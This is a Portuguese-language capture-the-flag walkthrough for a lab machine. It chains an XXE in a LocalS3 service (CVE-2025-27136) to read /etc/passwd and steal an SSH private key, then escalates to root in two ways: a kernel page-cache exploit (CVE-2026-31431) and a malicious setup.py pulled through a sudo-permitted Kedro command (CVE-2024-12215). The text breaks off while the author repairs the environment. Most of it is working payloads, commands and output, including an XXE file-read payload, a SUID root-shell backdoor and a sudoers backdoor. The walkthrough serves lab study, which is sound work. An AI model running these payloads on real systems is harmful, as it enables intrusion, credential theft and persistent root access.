---
tags:
  - ctf
  - walkthrough
  - didatico
  - localS3
  - kedro
  - xxe
  - copyfail
  - cve-2025-27136
  - cve-2024-12215
  - cve-2026-31431
  - oscp
alvo: 192.168.139.242
servico: LocalS3 (porta 8080) + SSH (porta 22)
cve:
  - CVE-2025-27136
  - CVE-2024-12215
  - CVE-2026-31431
nivel: intermediario
status: comprometido (root) — dois caminhos validados
---

# Walkthrough Didático — Bossline (LocalS3 XXE → Kedro RCE / CopyFail)

> 🎯 **Objetivo deste documento:** te dar o passo a passo **exato** para replicar, do zero, o comprometimento total da máquina `192.168.139.242`. O lab foi desenhado em torno de uma cadeia XXE → Kedro (CVE-2024-12215), mas ao longo da exploração real encontramos um obstáculo de ambiente no caminho do Kedro e usamos um segundo exploit (CopyFail, CVE-2026-31431) para conseguir root primeiro — e depois voltamos e **consertamos o ambiente para completar o caminho "oficial"** também. Os dois caminhos estão documentados aqui, na ordem em que realmente aconteceram, com a lógica de decisão explicada.

📂 **Exploit/payload e wordlists criados nesta exploração** estão em [`Artefatos/`](Artefatos/) (`xxe_passwd.xml`, `xxe_sshkey.xml`, `setup_hacked_v1.py`, `setup_hacked_v2.py`, `pyproject_proj.toml`).

---

## Como usar este documento

Para cada etapa você vai encontrar:

- **O que fazer** — o comando exato
- **Como o comando foi montado** — cada flag/parâmetro explicado
- **Saída obtida** — o resultado real visto durante a exploração
- **O que observar** — o que prestar atenção na saída
- **Por quê** — a lógica por trás da decisão, para você repetir o raciocínio em outro alvo

---

## Fase 0 — Preparação (VPN)

### O que fazer

```bash
sudo openvpn --config /home/cyberia/Downloads/universal.ovpn --daemon --log /tmp/openvpn.log
ip addr show tun0 | grep "inet "
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `sudo` | O `openvpn` precisa de privilégio de root para criar a interface virtual `tun0` e alterar tabela de rotas. |
| `--config .../universal.ovpn` | Arquivo de configuração do cyber range (servidor, certificados, chaves) — não precisa editar. |
| `--daemon` | Roda em background, devolvendo o terminal. |
| `--log /tmp/openvpn.log` | Sem isso, com `--daemon` você perde toda a saída de diagnóstico se a conexão falhar. |
| `ip addr show tun0` / `grep "inet "` | Confirma que a interface subiu e pegou IP (o espaço depois de `inet` evita casar `inet6`). |

### Saída obtida

```
inet 192.168.45.205/24 brd 192.168.45.255 scope global tun0
```

### O que observar

Guarde esse IP (`192.168.45.205` nesta sessão — **pode mudar** em reconexões futuras, sempre reconfirme antes de montar payloads que dependem dele, como reverse shells ou servidores HTTP de exfiltração).

### Por quê

Sem VPN ativa, nenhum pacote chega na rede do lab (`192.168.x.x`). É o primeiro passo, sempre.

---

## Fase 1 — Reconhecimento (Nmap em duas etapas)

### O que fazer

```bash
# Etapa 1: portas abertas, rápido
ports=$(nmap -p- --open -T5 --min-rate=5000 -Pn -n 192.168.139.242 2>/dev/null | grep '^[0-9]' | cut -d'/' -f1 | tr '\n' ',' | sed 's/,$//')
echo "Portas: $ports"

# Etapa 2: detalhado, só nas portas achadas
nmap -p$ports -sC -sV -oN /tmp/nmap_192.168.139.242.txt 192.168.139.242
```

### Como o comando foi montado

| Parâmetro | O que faz | Por que aqui |
|---|---|---|
| `-p-` | Varre **todas** as 65535 portas TCP | Não sabemos de antemão o que está aberto — diferente de um lab que já informa a porta. |
| `--open` | Só mostra portas com estado `open` | Reduz ruído — não nos interessa `closed`/`filtered` nesta fase. |
| `-T5 --min-rate=5000` | Timing agressivo e taxa mínima de pacotes/segundo | Sacrifica alguma discrição por velocidade — aceitável em lab controlado. |
| `-Pn` | Pula host discovery (ping) | Muitos labs bloqueiam ICMP; sem `-Pn` o nmap pode declarar o host "down" e nem escanear. |
| `-n` | Não resolve DNS reverso | Mais rápido, sem depender de resolução de nomes. |
| `cut -d'/' -f1` / `tr` / `sed` | Extrai só o número da porta de cada linha (`80/tcp` → `80`) e junta tudo separado por vírgula, removendo a vírgula final | Formato exato que o `nmap -p` da segunda etapa espera (`-p22,8080`). |
| `-sC -sV` (etapa 2) | Scripts padrão do NSE + detecção de versão | Só vale a pena rodar isso nas portas que **sabemos** estarem abertas — evita gastar 20x mais tempo escaneando 65535 portas com scripts. |
| `-oN` | Salva saída em texto legível | Registro para consulta posterior. |

### Saída obtida

```
Portas: 22,8080

PORT     STATE SERVICE VERSION
22/tcp   open  ssh
8080/tcp open  http
```

### O que observar

Duas portas: **22 (SSH)** — provável caminho de acesso pós-exploração — e **8080 (HTTP)** — candidata a hospedar a aplicação vulnerável. A ausência de porta 80/443 "tradicional" sugere que o serviço web roda numa porta alternativa (comum em ambientes de desenvolvimento/simulação, como o "LocalS3" do enunciado do lab).

### Por quê

A lógica de duas etapas (rápida → detalhada) evita o erro clássico de rodar `-sC -sV` em todas as 65535 portas, o que pode levar dezenas de minutos. Primeiro descobre **onde** olhar, depois olha a fundo só ali.

---

## Fase 2 — Identificando o serviço na porta 8080

### O que fazer

```bash
curl -sI --max-time 10 http://192.168.139.242:8080/
curl -s --max-time 10 http://192.168.139.242:8080/
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `-s` | Silencioso, sem barra de progresso. |
| `-I` | Só headers (`HEAD`), fingerprint rápido. |
| `--max-time 10` | Timeout de 10s — evita ficar preso se o serviço não responder. |
| Segundo comando (sem `-I`) | Pega o corpo da resposta também, para ver o conteúdo real. |

### Saída obtida

```
HTTP/1.1 400 Bad Request
<ListAllMyBucketsResult><Buckets/><Owner><DisplayName>LocalS3</DisplayName><ID>001</ID></Owner></ListAllMyBucketsResult>
```

### O que observar

O corpo da resposta é **XML no formato exato da API do Amazon S3** (`ListAllMyBucketsResult`), e o campo `DisplayName` literalmente diz **"LocalS3"** — um emulador local de S3. Isso confirma exatamente o serviço citado no enunciado do lab.

### Por quê

Identificar a tecnologia correta antes de buscar exploit evita perder tempo com CVEs de produtos errados. Aqui o próprio XML "se denunciou".

---

## Fase 3 — Pesquisando a vulnerabilidade (CVE-2025-27136)

### O que fazer

Pesquisa web pelo termo do enunciado do lab (`XXE` + `LocalS3`). **Atenção:** o enunciado cita "CVE-2025-25036", mas essa numeração está **incorreta/não existe publicamente** — a vulnerabilidade real de XXE no `CreateBucketConfiguration` do LocalS3 é catalogada como **CVE-2025-27136** (confirmado via NVD e blog da OffSec). Isso é comum em enunciados de lab — sempre valide o CVE citado contra fontes primárias (NVD, fornecedor) antes de gastar tempo procurando o número errado.

### O que a pesquisa revelou

- **Endpoint vulnerável:** `PUT /<nome-do-bucket>` (endpoint de criação de bucket, que aceita um corpo XML `CreateBucketConfiguration`)
- **Causa raiz:** o parser XML do LocalS3 não desabilita resolução de entidades externas (XXE clássico)
- **Payload de referência:**
  ```xml
  <?xml version="1.0" encoding="ISO-8859-1"?>
  <!DOCTYPE foo [
    <!ELEMENT foo ANY >
    <!ENTITY xxe SYSTEM "file:///etc/passwd" >
  ]>
  <CreateBucketConfiguration>
    <LocationConstraint>&xxe;</LocationConstraint>
  </CreateBucketConfiguration>
  ```

### Por quê

Nunca copie um payload de exploit sem entender a estrutura. Aqui, a tag `<LocationConstraint>` é o campo que a aplicação normalmente usaria para saber "em que região salvar o bucket" (ex: `us-east-1`) — como o parser expande entidades externas antes de processar o XML, a entidade `&xxe;` é substituída pelo **conteúdo do arquivo lido do disco** antes mesmo da aplicação processar a tag.

---

## Fase 4 — Explorando o XXE: lendo `/etc/passwd`

### O que fazer

```bash
cat > /tmp/xxe_passwd.xml << 'EOF'
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///etc/passwd" >
]>
<CreateBucketConfiguration>
  <LocationConstraint>&xxe;</LocationConstraint>
</CreateBucketConfiguration>
EOF

curl -s -X PUT http://192.168.139.242:8080/pwn-bucket \
  -H "Content-Type: application/xml" \
  --data-binary @/tmp/xxe_passwd.xml

curl -s "http://192.168.139.242:8080/pwn-bucket?location"
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `-X PUT` | Método HTTP exigido pela API S3 para criar um bucket (`PUT /nome-do-bucket`). |
| `-H "Content-Type: application/xml"` | Informa ao servidor que o corpo é XML, para que o parser XML seja de fato acionado (sem isso, a aplicação pode tratar o corpo como texto puro e não processar o `DOCTYPE`). |
| `--data-binary @arquivo.xml` | Envia o conteúdo exato do arquivo como corpo da requisição, sem transformação (equivalente ao uso já visto em labs anteriores para preservar formatação binária/XML). |
| `pwn-bucket` | Nome arbitrário do bucket que estamos criando — pense nisso como o "nome do arquivo" que vamos consultar depois. |
| **Segundo curl:** `?location` | Parâmetro de query da API S3 real (`GetBucketLocation`) que devolve o campo `LocationConstraint` salvo na criação do bucket — é exatamente **onde a entidade XXE foi armazenada**, então ler esse campo de volta é como "recuperar" o resultado da exfiltração. |

### Saída obtida (na consulta `?location`)

```xml
<LocationConstraint><LocationConstraint>root:x:0:0:root:/root:/bin/bash
...
bosco:x:1000:1000::/home/bosco:/bin/bash
</LocationConstraint></LocationConstraint>
```

### O que observar

1. A **criação do bucket** (`PUT`) responde só com uma confirmação genérica (`<CreateBucketResult>`) — **não** mostra o conteúdo lido ali. É preciso saber, pela lógica da API S3, que o campo teria ficado armazenado e pode ser **relido depois** via `?location`. Esse é o insight chave desta fase: a exploração de XXE aqui é em **duas etapas** (gravar → reler), não uma só.
2. No conteúdo de `/etc/passwd`, o usuário de interesse é **`bosco`**, com home em `/home/bosco` e shell `/bin/bash` (usuários de sistema geralmente têm `/usr/sbin/nologin` — um usuário com shell interativo real é o alvo natural para tentar acesso).

### Por quê

Todo XXE "cego" (sem reflexão direta na resposta) precisa de um jeito de recuperar o dado exfiltrado. Aqui a própria API S3 nos dá esse mecanismo de graça: qualquer campo que a aplicação guarda e permite consultar de volta (como `LocationConstraint`) serve de canal de saída.

---

## Fase 5 — Exfiltrando a chave SSH privada

### O que fazer

```bash
cat > /tmp/xxe_sshkey.xml << 'EOF'
<?xml version="1.0" encoding="ISO-8859-1"?>
<!DOCTYPE foo [
  <!ELEMENT foo ANY >
  <!ENTITY xxe SYSTEM "file:///home/bosco/.ssh/id_rsa" >
]>
<CreateBucketConfiguration>
  <LocationConstraint>&xxe;</LocationConstraint>
</CreateBucketConfiguration>
EOF

curl -s -X PUT http://192.168.139.242:8080/pwn-key \
  -H "Content-Type: application/xml" --data-binary @/tmp/xxe_sshkey.xml

curl -s "http://192.168.139.242:8080/pwn-key?location" > /tmp/raw_key_response.txt
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `file:///home/bosco/.ssh/id_rsa` | Caminho da chave privada SSH do usuário identificado na Fase 4 — o caminho padrão (`~/.ssh/id_rsa`) é sempre a primeira tentativa depois de identificar um usuário com shell interativo. |
| `pwn-key` | Novo nome de bucket (cada `PUT` de bucket precisa de nome próprio/único). |

### Saída obtida (resumida)

```
<LocationConstraint><LocationConstraint>-----BEGIN OPENSSH PRIVATE KEY-----
b3BlbnNzaC1rZXktdjEA...
-----END OPENSSH PRIVATE KEY-----
</LocationConstraint></LocationConstraint>
```

### O que observar

A chave veio **envolvida** pelas tags `<LocationConstraint>` duplicadas (a aplicação escapa/reflete o próprio nome da tag duas vezes na resposta desse endpoint específico) — isso **não faz parte da chave**, é só o "invólucro" XML da resposta. Precisa ser removido antes de usar o arquivo.

### Por quê

Uma vez identificado um usuário válido com home própria, a chave SSH privada é sempre o alvo mais valioso para exfiltrar via LFI/XXE — ela concede acesso de shell direto, sem precisar quebrar senha.

---

## Fase 6 — Limpando e validando a chave SSH

### O que fazer

```bash
# Extrai só o bloco da chave, ignorando lixo antes/depois
sed -n '/-----BEGIN OPENSSH PRIVATE KEY-----/,/-----END OPENSSH PRIVATE KEY-----/p' /tmp/raw_key_response.txt > /tmp/bosco_id_rsa

# Remove o texto colado antes do "BEGIN" na mesma linha
sed -i 's/^.*-----BEGIN OPENSSH PRIVATE KEY-----/-----BEGIN OPENSSH PRIVATE KEY-----/' /tmp/bosco_id_rsa

# Remove a tag de fechamento colada depois do "END"
sed -i '/<\/LocationConstraint>/d' /tmp/bosco_id_rsa

chmod 600 /tmp/bosco_id_rsa

ssh-keygen -y -f /tmp/bosco_id_rsa
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `sed -n '/padrão1/,/padrão2/p'` | Modo "no-print" (`-n`) + comando `p` (print): imprime **só** o intervalo de linhas entre o primeiro padrão encontrado e o segundo (inclusive) — é assim que isolamos exatamente o bloco `BEGIN...END` da chave, descartando tudo antes e depois. |
| `sed -i 's/^.*-----BEGIN.../-----BEGIN.../' ` | Como a tag XML e o "BEGIN" ficaram **na mesma linha** (colados, sem quebra de linha entre eles), o `sed -n` do passo anterior não conseguiu separar isso — esse segundo `sed` corta tudo antes de "BEGIN" **naquela linha específica**, deixando só a partir do marcador. |
| `sed -i '/<\/LocationConstraint>/d'` | Deleta (`d`) a linha inteira que contém a tag de fechamento residual, que sobrou grudada depois do "END". |
| `chmod 600` | SSH **recusa** usar chaves privadas com permissão de leitura para grupo/outros (`400`/`600` são aceitos, `644` não) — passo obrigatório sempre que uma chave é criada/copiada manualmente. |
| `ssh-keygen -y -f arquivo` | Deriva e imprime a **chave pública** correspondente à privada, sem tentar conectar em lugar nenhum — é o jeito mais rápido de validar que o arquivo é uma chave privada **sintaticamente correta** antes de tentar usá-la de verdade. |

### Saída obtida

```
ssh-rsa AAAAB3NzaC1yc2EAAAADAQAB... bosco@bossline
```

### O que observar

O comentário no final da chave pública derivada (`bosco@bossline`) já revela o **hostname da máquina** (`bossline`) — informação de graça, útil para confirmar mais adiante (`hostname` retornou o mesmo valor).

### Por quê

Validar a chave com `ssh-keygen -y` **antes** de tentar SSH evita perder tempo depurando "por que o SSH não conecta" quando na verdade o problema era um artefato de formatação (tags XML coladas) no arquivo da chave — um erro comum ao extrair segredos de dentro de respostas XML/JSON.

---

## Fase 7 — Acesso via SSH e primeira flag

### O que fazer

```bash
ssh -i /tmp/bosco_id_rsa -o StrictHostKeyChecking=no bosco@192.168.139.242 \
  "id; whoami; hostname; sudo -l 2>&1"
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `-i /tmp/bosco_id_rsa` | Indica qual chave privada usar para autenticação (em vez da chave padrão `~/.ssh/id_rsa` do atacante). |
| `-o StrictHostKeyChecking=no` | Aceita a chave do host automaticamente, sem prompt interativo de confirmação — necessário em scripts/automação onde não há um humano para digitar "yes". |
| `bosco@192.168.139.242` | Usuário identificado na Fase 4/exfiltrado na Fase 5. |
| Comando remoto entre aspas | Executa os comandos direto, sem abrir uma shell interativa — suficiente para uma primeira checagem de acesso e privilégios. |

### Saída obtida

```
uid=1001(bosco) gid=1002(bosco) groups=1002(bosco)
bosco
bossline
User bosco may run the following commands on bossline:
    (ALL) NOPASSWD: /usr/local/bin/kedro
```

### Coletando a flag de usuário

```bash
ssh -i /tmp/bosco_id_rsa -o StrictHostKeyChecking=no bosco@192.168.139.242 "cat /home/bosco/local.txt"
```

```
e3ee3ef3e960cadf706607b42d5a23ff
```

### O que observar

**Duas informações decidem o resto da exploração:**
1. Acesso SSH funcionando como `bosco` (não-root).
2. `sudo -l` mostra que `bosco` pode rodar **qualquer coisa** com `/usr/local/bin/kedro` como root, **sem senha** (`NOPASSWD`) — esse é o vetor de escalação de privilégio pretendido no lab (Kedro, CVE-2024-12215).

### Por quê

`sudo -l` deveria ser **sempre** o primeiro comando de pós-exploração assim que se ganha um shell — é a forma mais direta de descobrir um caminho de privesc sem precisar rodar scripts pesados como LinPEAS de cara.

---

# CAMINHO A — CopyFail (CVE-2026-31431): atalho universal de kernel

Antes de resolver o caminho "oficial" do Kedro, usamos este exploit porque **é mais rápido e não depende de nenhum detalhe de configuração da aplicação** — só do kernel do host. Foi o primeiro root obtido nesta sessão.

## Fase A1 — Confirmando que o kernel é vulnerável

### O que fazer

```bash
ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 \
  "uname -a; cat /etc/os-release; python3 -c \"import socket; print(hasattr(socket,'AF_ALG'))\""
```

### O que a saída revelou

```
Linux bossline 5.4.0-211-generic #231-Ubuntu SMP Tue Mar 11 17:06:58 UTC 2025 x86_64
Ubuntu 20.04.3 LTS (Focal Fossa)
True
```

### O que observar

- **Data de compilação do kernel: março/2025.** O CVE-2026-31431 (apelidado "Copy Fail") foi divulgado publicamente em **abril/2026** — ou seja, este kernel é **anterior à correção**, logo vulnerável por definição de janela de tempo.
- `socket.AF_ALG` retornando `True` confirma que o suporte à API de criptografia do kernel (usada pelo exploit) está disponível em espaço de usuário via Python puro, sem precisar compilar nada em C.

### Por quê

**Nunca rode um exploit de kernel às cegas.** Confirmar a janela de versão/data de build e a presença dos recursos que o exploit depende (aqui, `AF_ALG`) evita travar/derrubar o serviço à toa em um alvo que já está patcheado.

## Fase A2 — Entendendo o exploit antes de rodar

O código (`copyfail.py`) foi lido linha a linha antes de ser usado. Resumo do que ele faz:

1. Abre o binário `/usr/bin/su` (que é **setuid root** no sistema) só para leitura, obtendo um descritor de arquivo (`fd`).
2. Usa a **Crypto API do kernel via socket `AF_ALG`** (um recurso legítimo do Linux, pensado para operações de criptografia em espaço de usuário) para realizar uma operação de "encrypt" especialmente montada.
3. Combinando essa operação com chamadas de **`splice()`** (uma syscall que move dados entre descritores de arquivo **dentro do kernel**, sem copiar para espaço de usuário), o exploit consegue **escrever 4 bytes por vez dentro da página de memória do kernel que armazena o conteúdo em cache (page cache) do arquivo `/usr/bin/su`** — sem nunca ter permissão de escrita real sobre o arquivo em disco.
4. Repetindo esse processo em blocos de 4 bytes, ele **substitui o conteúdo executável** do `su` em cache por um mini-programa próprio (compactado com `zlib`, só 160 bytes) que faz:
   ```
   setuid(0)                 # garante privilégio real de root no processo
   execve("/bin/sh", NULL)   # substitui o processo atual por uma shell
   ```
5. No final, o próprio script chama `os.system("su")` — como o **arquivo `/usr/bin/su` continua marcado como `setuid root` no disco** (a corrupção foi só no conteúdo em cache, não nos metadados/permissões), o kernel executa esse binário com privilégio de root, só que agora rodando o **código substituído**, que imediatamente vira uma shell root.

### Por quê essa técnica funciona (a causa raiz)

O bug está numa falha lógica de **verificação de integridade ausente** entre a Crypto API (`AF_ALG`) e o subsistema de page cache do kernel: a Crypto API tinha permissão de escrever bytes de resultado criptográfico numa página que **também** era, ao mesmo tempo, a página de código executável em cache de um binário no disco — e o kernel não impedia esse cruzamento. Por isso é chamada de vulnerabilidade "universal": não depende de race condition nem de offsets específicos de uma distro — é determinística e funciona em qualquer kernel Linux não corrigido de 2017 até a correção.

## Fase A3 — Enviando e executando o exploit

### O que fazer

```bash
scp -i /tmp/bosco_id_rsa -o StrictHostKeyChecking=no \
  /home/cyberia/Desktop/DCPT/copyfail.py bosco@192.168.139.242:/tmp/copyfail.py

ssh -i /tmp/bosco_id_rsa -o StrictHostKeyChecking=no bosco@192.168.139.242 \
  "python3 /tmp/copyfail.py" << 'EOF'
id
whoami
hostname
cat /root/*.txt 2>&1
ls -la /root
exit
EOF
```

### Como o comando foi montado

| Parâmetro | O que faz |
|---|---|
| `scp -i chave ... origem destino` | Copia o script Python para `/tmp` no alvo, usando a mesma chave SSH já validada — sintaxe idêntica ao `ssh`, só troca o binário. |
| `ssh ... "python3 /tmp/copyfail.py" << 'EOF' ... EOF` | Aqui está o pulo do gato: o script termina chamando `os.system("su")`, que **substitui o processo atual por uma shell interativa**. Como não temos um terminal interativo de verdade nessa automação, usamos um **heredoc** (`<< 'EOF' ... EOF`) para alimentar comandos via **stdin** — o mesmo canal de entrada que o processo Python (e depois a shell `su` que o substitui) está lendo. Ou seja: os comandos entre `EOF`s **não são digitados no script**, eles ficam "esperando" no buffer de entrada e são consumidos automaticamente pela shell root assim que ela nasce. |
| `id; whoami; hostname; cat /root/*.txt; ls -la /root; exit` | Bateria de comandos de confirmação — sempre confirme **uid**, **hostname** (bate com o que já sabíamos) e tente ler qualquer coisa que pareça flag antes de finalizar (`exit` fecha a shell root de forma limpa). |

### Saída obtida

```
uid=0(root) gid=1002(bosco) groups=1002(bosco)
root
bossline
2fa715fc34e9f8d1a9213d7fb60e8e47      ← conteúdo de /root/proof.txt
cat: /root/root.txt: No such file or directory
total 36
-rw------- 1 root root 33 Jul 11 15:37 proof.txt
```

### O que observar

1. **`uid=0(root)`** confirma a escalação — mas repare que `gid` continua `1002(bosco)`: o exploit eleva o **uid efetivo do processo** via `setuid(0)`, não necessariamente troca todos os grupos — isso não afeta a capacidade de ler/escrever como root, mas é um detalhe que separa quem entende o exploit de quem só copia e cola.
2. `cat /root/root.txt` deu **"No such file or directory"** — o arquivo de flag neste lab não se chama `root.txt`, e sim **`proof.txt`**. É a mesma lição de sempre: **tente ler o conteúdo de candidatos plausíveis, não assuma o nome do arquivo.**

### Por quê

Este é o caminho **mais rápido possível** para privesc quando o kernel está desatualizado — não depende de nenhuma peculiaridade da aplicação (Kedro, sudoers, etc.), só da versão do kernel. Em qualquer pentest real, checar a data/versão do kernel logo após o primeiro acesso de usuário é um hábito que vale ouro.

---

# CAMINHO B — Kedro `micropkg pull` (CVE-2024-12215): o caminho "oficial" do lab

Este é o vetor que o enunciado do lab realmente pede para ser explorado. A primeira tentativa **falhou** por um detalhe de ambiente do alvo — documentamos o erro e a correção, porque isso é tão importante quanto o exploit em si.

## Fase B1 — Entendendo a vulnerabilidade

**CVE-2024-12215** afeta o Kedro (framework de pipelines de dados em Python) até a versão 0.19.8. O comando `kedro micropkg pull <url-ou-caminho>` serve para baixar um "micro-pacote" (um pedaço reutilizável de pipeline) publicado por outra pessoa e instalá-lo no projeto atual.

**A falha:** para descobrir as dependências do pacote baixado, o Kedro chama internamente a função `project_wheel_metadata()` (da biblioteca `build`, usada por qualquer ferramenta Python moderna para "construir" pacotes). Só que essa função, para extrair metadados, **executa de fato o `setup.py`** do pacote baixado (é assim que `setup.py` sempre funcionou em Python — ele é código arbitrário, não um arquivo de configuração declarativo). Como neste lab o comando `kedro` pode ser rodado como **root via sudo sem senha**, qualquer código dentro desse `setup.py` malicioso roda **como root**.

### Por quê isso é grave

A ideia de "baixar um pacote de pipeline" parece inofensiva, mas o **processo de instalação de qualquer pacote Python baseado em `setup.py`** sempre foi, por design, execução de código arbitrário — isso não é um bug do Python, é uma característica antiga e mal-entendida do ecossistema `setuptools`. O CVE aqui é o **Kedro rodar esse processo automaticamente, sem isolar ou avisar o usuário**, dentro de um fluxo (`sudo kedro ...`) que já roda com privilégio elevado.

## Fase B2 — Criando o pacote malicioso (1ª tentativa)

### O que fazer

```bash
mkdir -p /tmp/kedro_pwn/hacked
cat > /tmp/kedro_pwn/hacked/setup.py << 'EOF'
import os
from setuptools import setup

os.system("cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash")
os.system("echo 'bosco ALL=(ALL) NOPASSWD:ALL' > /etc/sudoers.d/bosco_pwn; chmod 440 /etc/sudoers.d/bosco_pwn")

setup(name="hacked", version="0.0.1")
EOF

cd /tmp/kedro_pwn && tar -czvf /tmp/hacked.tar.gz hacked
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `mkdir -p .../hacked` | Cria a pasta que vai virar a raiz do "pacote" Python malicioso. |
| `setup.py` com `os.system(...)` | O `setup.py` é um **script Python normal** — qualquer código válido dentro dele roda assim que o arquivo é importado/executado pela ferramenta de build. Aqui, ao invés de definir metadados de pacote de verdade, ele só executa dois comandos de shell. |
| `cp /bin/bash /tmp/rootbash; chmod 4755 /tmp/rootbash` | Copia o `bash` para um novo binário e liga o **bit SUID** (`4755` = permissões normais `755` + bit `4000` de *set-user-ID*) — isso faz esse binário **sempre rodar com o dono do arquivo como usuário efetivo**, que será `root` (já que o processo que o cria é root). Resultado: qualquer usuário que rodar `/tmp/rootbash -p` vira root, permanentemente, mesmo depois do processo original terminar. |
| `echo '... NOPASSWD:ALL' > /etc/sudoers.d/...` | Backdoor alternativo: cria um arquivo de sudoers dando a `bosco` poder de rodar **qualquer** comando como root sem senha (redundante com o `rootbash`, mas serve como segunda porta dos fundos caso a primeira seja limpa). |
| `setup(name=..., version=...)` | Chamada padrão do `setuptools` — sem ela, ferramentas de build reclamariam de "pacote inválido"; com ela, o script "parece" um `setup.py` legítimo. |
| `tar -czvf hacked.tar.gz hacked` | Empacota a pasta num `.tar.gz` — o formato que o `pip download`/`kedro micropkg pull` espera ao buscar um pacote via URL (sdist clássico). |

### Por quê (decisão de design do payload)

Optamos por **dois backdoors independentes** (SUID bash + sudoers) porque, em pentest real, é boa prática não depender de um único mecanismo de persistência — se um for detectado/removido pelo defensor, o outro continua funcionando.

## Fase B3 — Servindo o pacote e disparando o ataque (1ª tentativa)

### O que fazer

```bash
MYIP=$(ip addr show tun0 | grep "inet " | awk '{print $2}' | cut -d/ -f1)
cd /tmp && python3 -m http.server 8000 --bind $MYIP &
```

Criando um projeto Kedro mínimo (necessário para o subcomando `micropkg` existir — ele só é registrado quando o Kedro CLI detecta um projeto válido no diretório atual):

```bash
ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 bash -s << 'REMOTE'
mkdir -p ~/proj/src/proj
cat > ~/proj/pyproject.toml << 'EOF'
[tool.kedro]
package_name = "proj"
project_name = "proj"
kedro_init_version = "0.19.8"
EOF
touch ~/proj/src/proj/__init__.py
REMOTE
```

Disparando o ataque:

```bash
ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 \
  "cd ~/proj && sudo /usr/local/bin/kedro micropkg pull http://192.168.45.205:8000/hacked.tar.gz"
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `awk '{print $2}' \| cut -d/ -f1` | Extrai só o endereço IP da linha `inet 192.168.45.205/24 ...` (o `awk` pega a 2ª coluna, `cut` remove a máscara `/24`). |
| `python3 -m http.server 8000 --bind $MYIP` | Sobe um servidor HTTP simples, escutando **apenas na interface da VPN** (`--bind`) — importante para servir o payload especificamente para o alvo, e não expor o arquivo em todas as interfaces de rede da sua máquina. |
| `pyproject.toml` com seção `[tool.kedro]` | O Kedro CLI só ativa comandos como `micropkg` quando reconhece a pasta atual como um "projeto Kedro" — a forma mais simples de sinalizar isso é esse arquivo mínimo, sem precisar rodar o assistente interativo `kedro new`. |
| `sudo /usr/local/bin/kedro micropkg pull <url>` | Reproduz exatamente a entrada liberada em `sudo -l` (Fase 7), passando a **URL do nosso servidor HTTP** como argumento — já que o sudoers não restringe argumentos, podemos passar qualquer URL. |

### Saída obtida (erro)

```
Trying to use 'pip download'...
Successfully downloaded hacked
...
The virtual environment was not created successfully because ensurepip is not available.
...
ModuleNotFoundError: No module named 'ensurepip'
```

### O que observar — o obstáculo

O download do pacote funcionou, mas a etapa seguinte (extrair metadados rodando o `setup.py`) **precisa criar um ambiente virtual Python isolado** (para não "sujar" o Python do sistema com as dependências do pacote sendo instalado) — e essa criação de venv, por padrão, tenta usar o módulo `ensurepip` para instalar o `pip` dentro do novo ambiente. Só que o Python 3.8 deste sistema **não tem esse módulo instalado** (comum em imagens Debian/Ubuntu enxutas, onde o pacote `python3.8-venv`/`ensurepip` foi removido para economizar espaço).

### Por quê isso acontece (investigação da causa)

Pesquisamos o código-fonte da biblioteca `build` (que o Kedro usa por baixo dos panos) e descobrimos uma regra específica: ela só evita precisar do `ensurepip` se detectar, no sistema, um **`pip` externo com versão ≥ 22.3** já instalado — nesse caso, cria o venv "vazio" (`with_pip=False`) e depois instala o pip nele copiando do pip externo, sem tocar no `ensurepip`. Checamos a versão do pip do sistema:

```bash
ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 "python3 -m pip --version"
# pip 20.0.2 from /usr/lib/python3/dist-packages/pip (python 3.8)
```

**Pip 20.0.2 é menor que 22.3** — por isso a biblioteca `build` caiu no caminho que **depende** do `ensurepip`, e esse módulo estava faltando. Encontramos a peça que faltava checando se havia uma versão mais nova do Python instalada:

```bash
ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 "find / -iname 'ensurepip' -type d 2>/dev/null"
# /usr/lib/python3.9/ensurepip
```

O sistema tinha **Python 3.9 com `ensurepip` completo** instalado em paralelo (usado por outra coisa no sistema), enquanto o **Python 3.8** (usado pelo `kedro`, conforme o shebang `#!/usr/bin/python3` do arquivo `/usr/local/bin/kedro`) não tinha.

---

## Fase B4 — Corrigindo o ambiente (usando o root já obtido via CopyFail)

Neste ponto **já tínhamos root** pelo Caminho A. Usamos esse acesso para copiar o módulo que faltava — sem isso, o caminho do Kedro simplesmente não teria como funcionar neste alvo específico.

### O que fazer

```bash
ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 "python3 /tmp/copyfail.py" << 'EOF'
cp -r /usr/lib/python3.9/ensurepip /usr/lib/python3.8/ensurepip
chown -R root:root /usr/lib/python3.8/ensurepip
chmod -R go+rX /usr/lib/python3.8/ensurepip
python3.8 -c "import ensurepip; print('OK', ensurepip.__file__)"
exit
EOF
```

Validando que o venv agora funciona de ponta a ponta:

```bash
ssh -i /tmp/bosco_id_rsa bosco@192.168.139.242 \
  "python3.8 -m venv /tmp/venvtest && /tmp/venvtest/bin/python3 -m pip --version && rm -rf /tmp/venvtest"
```

### Como o comando foi montado

| Parte | O que faz |
|---|---|
| `cp -r /usr/lib/python3.9/ensurepip /usr/lib/python3.8/ensurepip` | Copia a pasta **inteira** do módulo (código + wheels de pip/setuptools embutidos) de uma instalação Python que já tinha o recurso, para a que não tinha. O módulo `ensurepip` é praticamente independente de versão menor do Python — só precisa existir no caminho de busca de módulos (`sys.path`) da versão certa. |
| `chown -R root:root` / `chmod -R go+rX` | Garante que o dono e as permissões da pasta copiada ficam **idênticos** ao padrão do resto do `/usr/lib` (leitura/execução para todos, escrita só para root) — evita que a cópia fique com permissões erradas herdadas do processo que a copiou. |
